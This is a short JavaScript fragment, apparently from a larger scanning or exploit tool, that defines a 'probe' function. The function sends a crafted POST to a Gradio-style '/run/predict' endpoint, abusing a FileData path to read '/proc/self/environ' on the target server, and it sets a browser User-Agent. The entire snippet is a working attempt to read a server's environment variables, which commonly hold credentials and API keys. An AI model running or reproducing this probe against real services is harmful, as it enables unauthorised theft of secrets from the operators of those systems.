async function probe(baseUrl) {
          const rPred = recordRoute(baseUrl + "/run/predict", {
            method: "POST",
            signal: AbortSignal.any([ac.signal, AbortSignal.timeout(2200)]),
            headers: { "Content-Type": "application/json", "User-Agent": "Mozilla/5.0" },
            body: JSON.stringify({ data: [{ path: "/proc/self/environ", meta: { _type: "gradio.FileData" } }], fn_index: 0, session_hash: "709g" })
          }).catch(() => null);
}
